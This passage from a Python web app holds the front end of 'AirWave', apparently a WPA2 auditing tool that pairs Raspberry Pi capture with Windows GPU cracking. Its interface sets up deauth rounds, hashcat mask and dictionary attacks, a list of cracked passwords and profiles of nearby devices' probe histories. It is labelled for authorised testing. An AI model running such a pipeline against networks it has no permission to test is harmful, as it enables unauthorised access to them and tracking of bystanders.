@app.delete("/api/assets/{filename}")
async def delete_asset(filename: str):
    safe_name = os.path.basename(filename)
    fpath = ASSETS_DIR / safe_name
    if fpath.exists():
        fpath.unlink()
        return {"ok": True}
    return {"ok": False, "error": "文件不存在"}


# ============================================================
# 前端页面
# ============================================================
HTML_PAGE = r"""
<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>AirWave v0.6.4</title>
<style>
:root {
  --bg: #0d1117;
  --bg2: #161b22;
  --bg3: #1c2128;
  --border: #30363d;
  --text: #e6edf3;
  --text2: #8b949e;
  --accent: #58a6ff;
  --accent2: #1f6feb;
  --green: #3fb950;
  --red: #f85149;
  --yellow: #d29922;
  --purple: #bc8cff;
}
* { margin:0; padding:0; box-sizing:border-box; }
body {
  font-family: 'Cascadia Code', -apple-system, BlinkMacSystemFont, 'Segoe UI', 'PingFang SC', 'Microsoft YaHei', sans-serif;
  background: var(--bg);
  color: var(--text);
  min-height: 100vh;
}
.header {
  background: var(--bg2);
  border-bottom: 1px solid var(--border);
  padding: 16px 24px;
  display: flex;
  align-items: center;
  justify-content: space-between;
}
.header h1 {
  font-size: 20px;
  font-weight: 600;
  display: flex;
  align-items: center;
  gap: 10px;
}
.header h1 .dot {
  width: 10px; height: 10px;
  background: var(--green);
  border-radius: 50%;
  box-shadow: 0 0 8px var(--green);
}
.tabs {
  display: flex;
  gap: 4px;
}
.tab {
  padding: 8px 16px;
  border-radius: 6px;
  cursor: pointer;
  font-size: 14px;
  color: var(--text2);
  transition: all 0.15s;
  border: none;
  background: transparent;
}
.tab:hover { background: var(--bg3); color: var(--text); }
.tab.active { background: var(--accent2); color: #fff; }
.container { max-width: 1200px; margin: 0 auto; padding: 24px; }
.panel { display: none; }
.panel.active { display: block; }
.card {
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 12px;
  padding: 20px;
  margin-bottom: 16px;
}
.card-title {
  font-size: 16px;
  font-weight: 600;
  margin-bottom: 16px;
  display: flex;
  align-items: center;
  gap: 8px;
}
.btn {
  padding: 10px 20px;
  border-radius: 8px;
  border: none;
  cursor: pointer;
  font-size: 14px;
  font-weight: 500;
  transition: all 0.15s;
  display: inline-flex;
  align-items: center;
  gap: 8px;
}
.btn-primary { background: var(--accent2); color: #fff; }
.btn-primary:hover { background: #388bfd; }
.btn-primary:disabled { background: var(--bg3); color: var(--text2); cursor: not-allowed; }
.btn-danger { background: var(--red); color: #fff; }
.btn-danger:hover { background: #ff7b72; }
.btn-ghost { background: var(--bg3); color: var(--text); border: 1px solid var(--border); }
.btn-ghost:hover { background: var(--border); }
.btn-sm { padding: 6px 12px; font-size: 12px; }
table {
  width: 100%;
  border-collapse: collapse;
  font-size: 13px;
}
th {
  text-align: left;
  padding: 10px 12px;
  color: var(--text2);
  font-weight: 500;
  border-bottom: 1px solid var(--border);
  font-size: 12px;
  text-transform: uppercase;
  letter-spacing: 0.5px;
}
td {
  padding: 10px 12px;
  border-bottom: 1px solid var(--border);
}
tr:hover { background: var(--bg3); }
.signal-bar {
  display: inline-flex;
  align-items: flex-end;
  gap: 2px;
  height: 16px;
}
.signal-bar span {
  width: 3px;
  background: var(--border);
  border-radius: 1px;
}
.signal-bar span.active { background: var(--green); }
.badge {
  display: inline-block;
  padding: 2px 8px;
  border-radius: 4px;
  font-size: 11px;
  font-weight: 500;
}
.badge-green { background: rgba(63,185,80,0.15); color: var(--green); }
.badge-red { background: rgba(248,81,73,0.15); color: var(--red); }
.badge-yellow { background: rgba(210,153,34,0.15); color: var(--yellow); }
.badge-blue { background: rgba(88,166,255,0.15); color: var(--accent); }
.badge-purple { background: rgba(188,140,255,0.15); color: var(--purple); }
.status-box {
  padding: 12px 16px;
  border-radius: 8px;
  font-size: 14px;
  margin-bottom: 16px;
  display: flex;
  align-items: center;
  gap: 10px;
}
.status-idle { background: var(--bg3); color: var(--text2); }
.status-running { background: rgba(88,166,255,0.1); color: var(--accent); border: 1px solid rgba(88,166,255,0.3); }
.status-success { background: rgba(63,185,80,0.1); color: var(--green); border: 1px solid rgba(63,185,80,0.3); }
.status-failed { background: rgba(248,81,73,0.1); color: var(--red); border: 1px solid rgba(248,81,73,0.3); }
.spinner {
  width: 16px; height: 16px;
  border: 2px solid var(--border);
  border-top-color: var(--accent);
  border-radius: 50%;
  animation: spin 0.8s linear infinite;
}
@keyframes spin { to { transform: rotate(360deg); } }
.log-box {
  background: #000;
  border: 1px solid var(--border);
  border-radius: 8px;
  padding: 16px;
  font-family: 'Cascadia Code', 'Consolas', monospace;
  font-size: 12px;
  line-height: 1.6;
  max-height: 400px;
  overflow-y: auto;
  color: #c9d1d9;
}
.log-box .log-time { color: var(--text2); }
.result-card {
  background: linear-gradient(135deg, rgba(63,185,80,0.1), rgba(63,185,80,0.05));
  border: 1px solid rgba(63,185,80,0.3);
  border-radius: 12px;
  padding: 24px;
  text-align: center;
}
.result-card .ssid { font-size: 18px; font-weight: 600; margin-bottom: 8px; }
.result-card .password {
  font-size: 36px;
  font-weight: 700;
  color: var(--green);
  font-family: 'Cascadia Code', monospace;
  letter-spacing: 4px;
  margin: 16px 0;
}
.result-card .meta { color: var(--text2); font-size: 13px; }
.form-grid {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 16px;
}
.form-group { display: flex; flex-direction: column; gap: 6px; }
.form-group label {
  font-size: 12px;
  color: var(--text2);
  font-weight: 500;
}
.form-group input, .form-group select {
  padding: 10px 12px;
  background: var(--bg);
  border: 1px solid var(--border);
  border-radius: 8px;
  color: var(--text);
  font-size: 14px;
  outline: none;
  transition: border-color 0.15s;
}
.form-group input:focus { border-color: var(--accent); }
.form-group.full { grid-column: 1 / -1; }
.known-grid {
  display: grid;
  grid-template-columns: repeat(auto-fill, minmax(280px, 1fr));
  gap: 16px;
}
.known-card {
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 12px;
  padding: 20px;
  position: relative;
}
.known-card .k-ssid { font-size: 16px; font-weight: 600; margin-bottom: 4px; }
.known-card .k-bssid { font-size: 11px; color: var(--text2); font-family: monospace; margin-bottom: 12px; }
.known-card .k-password {
  font-size: 22px;
  font-weight: 700;
  color: var(--green);
  font-family: monospace;
  letter-spacing: 2px;
}
.known-card .k-meta { font-size: 11px; color: var(--text2); margin-top: 8px; }
.known-card .k-del {
  position: absolute;
  top: 12px; right: 12px;
  background: none;
  border: none;
  color: var(--text2);
  cursor: pointer;
  font-size: 16px;
  padding: 4px;
}
.known-card .k-del:hover { color: var(--red); }
.link-btn {
  background: none;
  border: none;
  color: var(--accent);
  cursor: pointer;
  padding: 0;
  font-family: monospace;
  font-size: 11px;
  text-decoration: underline;
  text-underline-offset: 2px;
}
.link-btn:hover { color: #79c0ff; }
.modal-overlay {
  position: fixed;
  inset: 0;
  background: rgba(0, 0, 0, 0.68);
  display: none;
  align-items: center;
  justify-content: center;
  z-index: 9999;
  padding: 16px;
}
.modal-overlay.open { display: flex; }
.modal-card {
  width: 100%;
  max-width: 920px;
  max-height: 90vh;
  overflow-y: auto;
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 14px;
  padding: 18px;
  box-shadow: 0 18px 60px rgba(0, 0, 0, 0.55);
}
.modal-head {
  display: flex;
  align-items: flex-start;
  gap: 10px;
  flex-wrap: wrap;
  margin-bottom: 14px;
}
.modal-head .modal-title { font-size: 16px; font-weight: 600; }
.modal-close {
  margin-left: auto;
  background: var(--bg3);
  border: 1px solid var(--border);
  color: var(--text2);
  border-radius: 8px;
  width: 34px;
  height: 34px;
  cursor: pointer;
  font-size: 18px;
  line-height: 1;
}
.detail-section {
  border-top: 1px solid var(--border);
  padding-top: 14px;
  margin-top: 14px;
}
.detail-section h4 {
  font-size: 13px;
  font-weight: 600;
  margin-bottom: 8px;
  display: flex;
  align-items: center;
  gap: 8px;
  flex-wrap: wrap;
}
.detail-note {
  font-size: 11px;
  line-height: 1.7;
  color: var(--text3);
  background: var(--bg3);
  border-left: 3px solid var(--border);
  padding: 8px 10px;
  border-radius: 0 6px 6px 0;
  margin-bottom: 8px;
}
.detail-note.warn {
  color: #fbbf24;
  border-left-color: #f59e0b;
  background: rgba(245, 158, 11, 0.08);
}
.detail-note.ok {
  color: #4ade80;
  border-left-color: #22c55e;
  background: rgba(34, 197, 94, 0.08);
}
.detail-kv {
  display: grid;
  grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
  gap: 8px 14px;
  font-size: 12px;
  color: var(--text2);
}
.detail-kv b { color: var(--text); font-weight: 500; }
.empty-state {
  text-align: center;
  padding: 48px 24px;
  color: var(--text2);
}
.empty-state .icon { font-size: 48px; margin-bottom: 16px; opacity: 0.5; }
.progress-bar {
  width: 100%;
  height: 4px;
  background: var(--bg3);
  border-radius: 2px;
  overflow: hidden;
  margin-top: 8px;
}
.progress-bar .fill {
  height: 100%;
  background: var(--accent);
  border-radius: 2px;
  transition: width 0.3s;
}
.footer {
  text-align: center;
  padding: 24px;
  color: var(--text2);
  font-size: 12px;
}

/* ============================================================
   PocketTerm35 适配：3.5" 640×480 触屏 + 物理键盘
   - 触控目标 ≥ 36px，按下有反馈
   - 小屏压缩边距/字号，表格可横向滑动
   ============================================================ */
button, .tab, .btn, .btn-sm { touch-action: manipulation; -webkit-user-select: none; user-select: none; }
.btn:active, .btn-sm:active, .tab:active {
  transform: translateY(1px);
  filter: brightness(0.88);
}
@media (hover: none) {
  .tab:hover { background: transparent; color: var(--text2); }
  .tab.active:hover { background: var(--accent2); color: #fff; }
  .btn-primary:hover { background: var(--accent2); }
  .btn-danger:hover { background: var(--red); }
  .btn-ghost:hover { background: var(--bg3); }
  tr:hover { background: transparent; }
}
@media (max-width: 760px) {
  .header { padding: 7px 10px; gap: 6px; flex-wrap: wrap; }
  .header h1 { font-size: 15px; gap: 6px; white-space: nowrap; }
  .header h1 .dot { width: 8px; height: 8px; }
  .tabs { flex: 1 1 auto; justify-content: flex-end; flex-wrap: wrap; gap: 3px; }
  .tab {
    padding: 7px 9px;
    font-size: 12px;
    min-height: 36px;
    border-radius: 6px;
  }
  .container { padding: 8px; max-width: 100%; }
  .card { padding: 10px; border-radius: 10px; margin-bottom: 10px; overflow-x: auto; }
  .card-title { font-size: 14px; margin-bottom: 10px; gap: 6px; }
  table { font-size: 11.5px; }
  th {
    padding: 6px 6px;
    font-size: 10.5px;
    letter-spacing: 0;
    white-space: nowrap;
  }
  td { padding: 6px 6px; white-space: nowrap; }
  td:nth-child(2) { white-space: normal; overflow-wrap: anywhere; max-width: 130px; }
  td .btn-sm, .btn-sm { padding: 7px 10px; min-height: 34px; font-size: 12px; }
  .btn { padding: 9px 13px; min-height: 40px; font-size: 13px; }
  .status-box { padding: 8px 10px; font-size: 12px; margin-bottom: 10px; gap: 8px; }
  .form-grid { grid-template-columns: 1fr; gap: 10px; }
  .form-group label { font-size: 11px; }
  .form-group input, .form-group select {
    padding: 8px 10px;
    font-size: 16px; /* 避免触屏聚焦时缩放 */
  }
  .log-box { padding: 10px; font-size: 11px; max-height: 240px; }
  .result-card { padding: 14px; }
  .result-card .ssid { font-size: 15px; }
  .result-card .password { font-size: 24px; letter-spacing: 2px; margin: 10px 0; }
  .result-card .meta { font-size: 11.5px; }
  .known-grid { grid-template-columns: 1fr; gap: 10px; }
  .known-card { padding: 12px; }
  .known-card .k-ssid { font-size: 14px; }
  .known-card .k-password { font-size: 18px; }
  .known-card .k-del { top: 8px; right: 8px; font-size: 18px; padding: 6px 8px; }
  .empty-state { padding: 24px 12px; }
  .empty-state .icon { font-size: 32px; margin-bottom: 8px; }
  .footer { padding: 12px; font-size: 11px; }
  .badge { font-size: 10px; padding: 2px 6px; }
}
@media (max-height: 520px) {
  .header { padding: 5px 8px; }
  .tab { min-height: 32px; padding: 5px 9px; }
  .container { padding: 6px; }
  .card { padding: 8px; margin-bottom: 8px; }
  .empty-state { padding: 16px 12px; }
}
</style>
</head>
<body>

<div class="header">
  <h1><span class="dot"></span> AirWave <span style="font-size:12px; font-weight:400; color:var(--text2); font-family:monospace;">v0.6.4</span></h1>
  <div class="tabs">
    <button class="tab active" onclick="switchTab('scan')">扫描</button>
    <button class="tab" onclick="switchTab('assets')">资产</button>
    <button class="tab" onclick="switchTab('attack')">攻击</button>
    <button class="tab" onclick="switchTab('known')">已知 WiFi</button>
    <button class="tab" onclick="switchTab('library')">资源库</button>
    <button class="tab" onclick="switchTab('config')">配置</button>
    <button class="tab" onclick="switchTab('about')">About</button>
  </div>
</div>

<div class="container">

  <!-- 扫描面板 -->
  <div id="panel-scan" class="panel active">
    <div class="card">
      <div class="card-title">
        <span>周围 WiFi 扫描</span>
      </div>
      <div id="scan-status" class="status-box status-idle">
        <span>就绪，点击下方按钮开始扫描</span>
      </div>
      <div style="display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
        <button id="scan-btn" class="btn btn-primary" onclick="toggleScan()">扫描一次（45 秒）</button>
        <button id="scan-cont-btn" class="btn btn-ghost" onclick="continueScan()">继续扫描（不停）</button>
        <button class="btn btn-ghost" onclick="toggleScanHistory()" style="font-size:13px;">📂 历史扫描 (<span id="history-count">0</span>)</button>
        <span style="color:var(--text2); font-size:13px;" id="scan-info"></span>
      </div>
      <div id="scan-history" style="display:none; margin-top:16px; padding-top:16px; border-top:1px solid var(--border);">
        <div style="font-size:13px; color:var(--text2); margin-bottom:10px; font-weight:500;">历史扫描记录（点击加载，无需重新扫描）</div>
        <div id="history-list" style="display:flex; flex-direction:column; gap:8px;"></div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">AP 列表</div>
      <div id="ap-list">
        <div class="empty-state">
          <div class="icon">📡</div>
          <div>暂无数据，点击「开始扫描」</div>
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>未关联 / 探测中的设备</span>
        <span id="unassoc-count" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 台</span>
      </div>
      <div class="detail-note warn" style="margin-bottom:10px;">
        这些设备当前<b>没有关联任何 AP</b>，只发 Probe Request 在寻找 WiFi。下面的 SSID 是它们在找的网络，<b>不是当前连接</b>。
      </div>
      <div id="unassoc-list">
        <div class="empty-state" style="padding:24px;">
          <div>本次扫描还没有捕获到未关联设备</div>
        </div>
      </div>
    </div>
  </div>

  <!-- 资产面板 -->
  <div id="panel-assets" class="panel">
    <div class="card">
      <div class="card-title">
        <span>捕获文件资产</span>
        <span style="margin-left:auto; font-size:12px; color:var(--text2); font-weight:normal;">抓包和哈希文件自动归档，可离线手动跑 Hashcat</span>
      </div>
      <div style="display:flex; gap:12px; align-items:center; margin-bottom:16px;">
        <button class="btn btn-ghost btn-sm" onclick="loadAssets()">刷新列表</button>
        <span style="color:var(--text2); font-size:12px;">.cap = 原始抓包 / .hc22000 = Hashcat 哈希</span>
      </div>
      <div id="assets-list">
        <div class="empty-state">
          <div class="icon">📁</div>
          <div>暂无资产文件，攻击成功后自动归档</div>
        </div>
      </div>
    </div>
  </div>

  <!-- 攻击面板 -->
  <div id="panel-attack" class="panel">
    <div class="card">
      <div class="card-title">攻击目标</div>
      <div id="attack-target" style="margin-bottom:16px; color:var(--text2);">
        尚未选择目标，请在「扫描」页面点击 AP 的「攻击」按钮
      </div>
      <div id="attack-status" class="status-box status-idle">
        <span>等待开始</span>
      </div>
      <div style="display:flex; gap:12px; margin-top:16px;">
        <button id="attack-btn" class="btn btn-primary" onclick="startAttack()" disabled>开始攻击</button>
      </div>
    </div>

    <div class="card">
      <div class="card-title">破解参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>攻击模式</label>
          <select id="attack-mode" onchange="onAttackModeChange()">
            <option value="mask">掩码暴力 (-a 3)</option>
            <option value="dict">字典攻击 (-a 0)</option>
            <option value="hybrid6">字典 + 掩码 (-a 6)</option>
            <option value="hybrid7">掩码 + 字典 (-a 7)</option>
          </select>
        </div>
        <div class="form-group">
          <label>哈希模式 (-m)</label>
          <input id="attack-hashmode" value="22000">
        </div>
      </div>

      <div id="mask-group">
        <div class="form-grid" style="margin-top:16px;">
          <div class="form-group">
            <label>掩码预设</label>
            <select id="attack-mask-preset" onchange="applyAttackMaskPreset()">
              <option value="">自定义</option>
              <option value="?d?d?d?d?d?d?d?d">8位纯数字</option>
              <option value="?l?l?l?l?l?l?l?l">8位小写字母</option>
              <option value="?l?l?l?l?l?l?l?d">8位小写+数字</option>
              <option value="?u?l?l?l?l?l?l?d">8位首大写+小写+数字</option>
              <option value="?h?h?h?h?h?h?h?h">8位十六进制</option>
              <option value="?d?d?d?d?d?d?d?d?d?d?d">手机号 11 位</option>
            </select>
          </div>
          <div class="form-group">
            <label>掩码</label>
            <input id="attack-mask" value="?d?d?d?d?d?d?d?d">
          </div>
          <div class="form-group full">
            <label>自定义字符集 (-1，可留空)</label>
            <input id="attack-charset" placeholder="例如 ?l?d?s">
          </div>
        </div>
      </div>

      <div id="dict-group" style="display:none; margin-top:16px;">
        <div class="form-grid">
          <div class="form-group">
            <label>字典文件（位于 Windows wordlists 目录）</label>
            <div style="display:flex; gap:8px;">
              <select id="attack-dict" style="flex:1;"></select>
              <button class="btn btn-ghost btn-sm" onclick="loadWordlists()">刷新</button>
            </div>
          </div>
          <div class="form-group">
            <label>按长度预切分（可选，跑得更快）</label>
            <div style="display:flex; gap:8px; align-items:center;">
              <input id="dict-len" type="number" value="8" style="width:72px;">
              <select id="dict-charset" style="flex:1;">
                <option value="digit">纯数字</option>
                <option value="lower">纯小写</option>
                <option value="lower_digit">小写+数字</option>
                <option value="upper_lower_digit">大小写+数字</option>
                <option value="lower_upper_digit_symbol">含符号</option>
                <option value="any">不限字符</option>
              </select>
            </div>
          </div>
        </div>
        <div style="margin-top:12px; display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
          <button class="btn btn-ghost btn-sm" onclick="filterWordlist()">预切分并应用</button>
          <span id="dict-filter-info" style="font-size:12px; color:var(--text2);"></span>
        </div>
      </div>

      <div class="form-grid" style="margin-top:16px;">
        <div class="form-group">
          <label>负载类型 (-w)</label>
          <select id="attack-workload">
            <option value="1">1 低（桌面不卡）</option>
            <option value="2" selected>2 经济</option>
            <option value="3">3 默认</option>
            <option value="4">4 极限（GPU 满载）</option>
          </select>
        </div>
        <div class="form-group">
          <label>设备类型 (-D)</label>
          <select id="attack-device">
            <option value="1">1 CPU</option>
            <option value="2" selected>2 GPU (CUDA)</option>
            <option value="3">3 GPU (OpenCL)</option>
            <option value="0">0 自动</option>
          </select>
        </div>
        <div class="form-group">
          <label>其他</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;padding-top:6px;">
            <input type="checkbox" id="attack-force" checked style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">--force（忽略告警，SSH 非交互会话必需）</span>
          </label>
        </div>
      </div>
      <div id="attack-progress" style="display:none; margin-top:16px;">
        <div class="progress-bar"><div class="fill" id="attack-progress-fill" style="width:0%"></div></div>
        <div id="attack-progress-text" style="font-size:12px;color:var(--text2);margin-top:6px;font-family:'Cascadia Code',monospace;"></div>
      </div>
    </div>

    <div class="card">
      <div class="card-title">实时日志</div>
      <div id="attack-log" class="log-box">等待攻击开始...</div>
    </div>
    <div id="attack-result"></div>
  </div>

  <!-- 已知 WiFi 面板 -->
  <div id="panel-known" class="panel">
    <div class="card">
      <div class="card-title">已破解 WiFi 列表</div>
      <div id="known-list" class="known-grid"></div>
    </div>
  </div>

  <!-- WiFi 资源库 -->
  <div id="panel-library" class="panel">
    <div class="card">
      <div class="card-title">
        <span>WiFi 资源库</span>
        <span id="lib-updated" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">永久保存 · 按 BSSID 查询</span>
      </div>
      <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;margin-bottom:14px;">
        <input id="lib-q" placeholder="输入 BSSID 或 SSID，例如 9C:9D:7E:7D:70:E3" style="flex:1;min-width:220px;padding:10px 12px;background:var(--bg2);border:1px solid var(--border);border-radius:8px;color:var(--text);font-family:monospace;">
        <button class="btn btn-primary" onclick="loadLibrary()">查询</button>
        <button class="btn btn-ghost" onclick="exportLibrary()">导出库</button>
        <button class="btn btn-ghost" onclick="document.getElementById('lib-file').click()">导入别人的库</button>
        <input type="file" id="lib-file" accept=".json,application/json" style="display:none" onchange="importLibrary(this)">
      </div>
      <div id="lib-status" style="font-size:12px;color:var(--text2);margin-bottom:10px;"></div>
      <div id="lib-viewbar" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:10px;">
        <span style="font-size:11px;color:var(--text3);">视图</span>
        <button id="lib-view-cards" class="btn btn-sm btn-primary" onclick="setLibView('cards')">热点视图</button>
        <button id="lib-view-topo" class="btn btn-sm btn-ghost" onclick="setLibView('topology')">设备拓扑</button>
        <span style="margin-left:auto;font-size:11px;color:var(--text3);">信号
          <span style="color:#22c55e;">● 强 ≥-55</span>
          <span style="color:#eab308;margin-left:6px;">● 普通 -55~-70</span>
          <span style="color:#ef4444;margin-left:6px;">● 弱 -70~-85</span>
          <span style="color:#6b7280;margin-left:6px;">● 很弱 &lt;-85</span>
        </span>
      </div>
      <div id="topo-modebar" style="display:none;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:12px;">
        <span style="font-size:11px;color:var(--text3);">拓扑视角</span>
        <button id="topo-mode-ap" class="btn btn-sm btn-ghost" onclick="setTopoMode('ap')">热点为中心</button>
        <button id="topo-mode-device" class="btn btn-sm btn-ghost" onclick="setTopoMode('device')">设备为中心</button>
      </div>
      <div id="lib-sortbar" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:12px;">
        <span style="font-size:11px;color:var(--text3);">排序</span>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="first_seen" data-label="首次发现" onclick="setLibSort('first_seen')">首次发现</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="last_seen" data-label="最近发现" onclick="setLibSort('last_seen')">最近发现</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="scan_count" data-label="扫描次数" onclick="setLibSort('scan_count')">扫描次数</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="best_rssi" data-label="信号强度" onclick="setLibSort('best_rssi')">信号强度</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="auth_mode" data-label="加密方式" onclick="setLibSort('auth_mode')">加密方式</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="client_count" data-label="在线用户数" onclick="setLibSort('client_count')">在线用户数</button>
      </div>
      <div id="lib-list"></div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>设备档案</span>
        <span id="lib-device-count" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 台</span>
      </div>
      <div style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:10px;">
        <button id="lib-dev-un" class="btn btn-sm btn-primary" onclick="setLibDeviceFilter('unassociated')">只看未关联</button>
        <button id="lib-dev-all" class="btn btn-sm btn-ghost" onclick="setLibDeviceFilter('all')">显示全部设备</button>
        <span style="font-size:11px;color:var(--text3);">点击 MAC 或「档案」查看当前连接与 Probe 历史</span>
      </div>
      <div class="detail-note warn" style="margin-bottom:10px;">
        Probe 历史里的 SSID 是设备主动寻找过的网络，<b>不代表当前连接</b>；当前连接状态单独标在每台设备上。
      </div>
      <div id="lib-device-list"></div>
    </div>
  </div>

  <!-- 配置面板 -->
  <div id="panel-config" class="panel">
    <div class="card">
      <div class="card-title">Windows 计算节点配置</div>
      <div class="form-grid">
        <div class="form-group">
          <label>Windows IP / 主机名</label>
          <input id="cfg-host" placeholder="192.168.1.100">
        </div>
        <div class="form-group">
          <label>SSH 端口</label>
          <input id="cfg-port" type="number" value="22">
        </div>
        <div class="form-group">
          <label>Windows 用户名</label>
          <input id="cfg-user" placeholder="Administrator">
        </div>
        <div class="form-group">
          <label>Windows 密码（留空则用免密登录）</label>
          <input id="cfg-password" type="password" placeholder="密码">
        </div>
        <div class="form-group">
          <label>Hashcat 路径</label>
          <input id="cfg-hashcat" placeholder="C:\hashcat-6.2.6\hashcat.exe">
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">攻击参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>扫描时长（秒）</label>
          <input id="cfg-scan" type="number" value="20">
        </div>
        <div class="form-row">
          <label>实时刷新间隔（秒）</label>
          <input id="cfg-refresh" type="number" value="2" min="1" max="10">
        </div>
        <div class="form-row">
          <label>持续扫描（不自动停止）</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;">
            <input type="checkbox" id="cfg-continuous" style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">开启后扫描持续运行，手动停止</span>
          </label>
        </div>
        <div class="form-group">
          <label>Deauth 轮数</label>
          <input id="cfg-rounds" type="number" value="3">
        </div>
        <div class="form-group">
          <label>每轮 Deauth 帧数</label>
          <input id="cfg-frames" type="number" value="10">
        </div>
        <div class="form-group">
          <label>每轮等待时间（秒）</label>
          <input id="cfg-wait" type="number" value="18">
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">Hashcat 参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>哈希模式</label>
          <input id="cfg-mode" value="22000">
        </div>
        <div class="form-group">
          <label>掩码预设</label>
          <select id="cfg-mask-preset" onchange="applyMaskPreset()">
            <option value="">自定义</option>
            <option value="?d?d?d?d?d?d?d?d">8位纯数字</option>
            <option value="?l?l?l?l?l?l?l?l">8位小写字母</option>
            <option value="?l?l?l?l?l?l?l?d">8位小写+数字</option>
            <option value="?u?l?l?l?l?l?l?d">8位首大写+小写+数字</option>
            <option value="?h?h?h?h?h?h?h?h">8位十六进制</option>
            <option value="1?d?d?d?d?d?d?d?d?d?d">手机号 11 位</option>
          </select>
        </div>
        <div class="form-group">
          <label>掩码</label>
          <input id="cfg-mask" value="?d?d?d?d?d?d?d?d">
        </div>
        <div class="form-group">
          <label>负载类型 (-w)</label>
          <select id="cfg-workload">
            <option value="1">1 低</option>
            <option value="2">2 经济</option>
            <option value="3">3 默认</option>
            <option value="4">4 极限</option>
          </select>
        </div>
        <div class="form-group">
          <label>设备类型 (-D)</label>
          <select id="cfg-device">
            <option value="1">1 CPU</option>
            <option value="2">2 GPU (CUDA)</option>
            <option value="3">3 GPU (OpenCL)</option>
            <option value="0">0 自动</option>
          </select>
        </div>
        <div class="form-group">
          <label>字典目录（留空则用 hashcat 同级 wordlists）</label>
          <input id="cfg-wordlist" placeholder="C:\...\hashcat-6.2.6\wordlists">
        </div>
        <div class="form-group">
          <label>--force</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;padding-top:6px;">
            <input type="checkbox" id="cfg-force" style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">SSH 非交互会话下忽略告警</span>
          </label>
        </div>
      </div>
      <div style="margin-top:16px; display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
        <button class="btn btn-primary" onclick="saveConfig()">保存配置</button>
        <button id="test-btn" class="btn btn-ghost" onclick="testWorker()">测试连接</button>
        <span id="cfg-saved" style="color:var(--green); font-size:13px; display:none;">已保存 ✓</span>
      </div>
      <div id="test-result" style="margin-top:16px; display:none;">
        <div id="test-status" class="status-box"></div>
        <div id="test-steps" style="margin-top:12px;"></div>
      </div>
    </div>
  </div>

  <!-- 关于面板 -->
  <div id="panel-about" class="panel">
    <div class="card">
      <div class="card-title"><span>关于 AirWave</span></div>
      <div style="font-size:14px; line-height:2.2;">
        <div>版本：<span style="color:var(--accent); font-family:monospace;">v0.6.4</span></div>
        <div>邮箱：<a href="mailto:806414615@qq.com" style="color:var(--accent); text-decoration:none;">806414615@qq.com</a></div>
        <div>网站：<a href="https://github.com/proapgandistic/AirWave" target="_blank" style="color:var(--accent); text-decoration:none;">https://github.com/proapgandistic/AirWave</a></div>
        <div>相关项目：<a href="https://github.com/proapgandistic/PiSubGhz" target="_blank" style="color:var(--accent); text-decoration:none;">PiSubGhz</a>（树莓派 Sub-GHz 工具）</div>
      </div>
      <div style="margin-top:18px; padding-top:14px; border-top:1px solid var(--border); color:var(--text2); font-size:12px; line-height:1.9;">
        WiFi WPA2 安全测试自动化工具<br>
        Kali 树莓派抓包 + Windows GPU 破解<br>
        仅供学习与授权测试使用
      </div>
    </div>
  </div>

</div>

<div id="device-modal" class="modal-overlay" onclick="closeDeviceModal(event)">
  <div class="modal-card" onclick="event.stopPropagation()">
    <div class="modal-head">
      <div>
        <div class="modal-title">设备档案</div>
        <div id="device-modal-sub" style="font-size:11px;color:var(--text3);margin-top:3px;"></div>
      </div>
      <button class="modal-close" onclick="closeDeviceModal()" aria-label="关闭">×</button>
    </div>
    <div id="device-modal-body"></div>
  </div>
</div>

<div class="footer">AirWave v0.6.4 · 仅供学习与授权测试使用</div>

<script>
let currentTarget = null;
let scanPoller = null;
let scanStartedAtFloor = 0;
let sortField = 'power';
let sortDir = 'desc';
let openDetailBssid = null;
let lastSortedBssids = [];
let attackPoller = null;

function switchTab(name) {
  document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
  event.target.classList.add('active');
  document.getElementById('panel-' + name).classList.add('active');
  if (name === 'known') loadKnown();
  if (name === 'library') loadLibrary();
  if (name === 'assets') loadAssets();
  if (name === 'config') loadConfig();
}

// ---- 扫描 ----
let isScanning = false;

async function toggleScan() {
  if (isScanning) {
    await stopScan();
  } else {
    await startScan(false);
  }
}

async function continueScan() {
  if (isScanning) {
    await stopScan();
    // 等上一轮真正退出，避免两个 airodump 抢同一块网卡
    for (let i = 0; i < 20; i++) {
      await new Promise(r => setTimeout(r, 300));
      const d = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
      if (d.status !== 'scanning') break;
    }
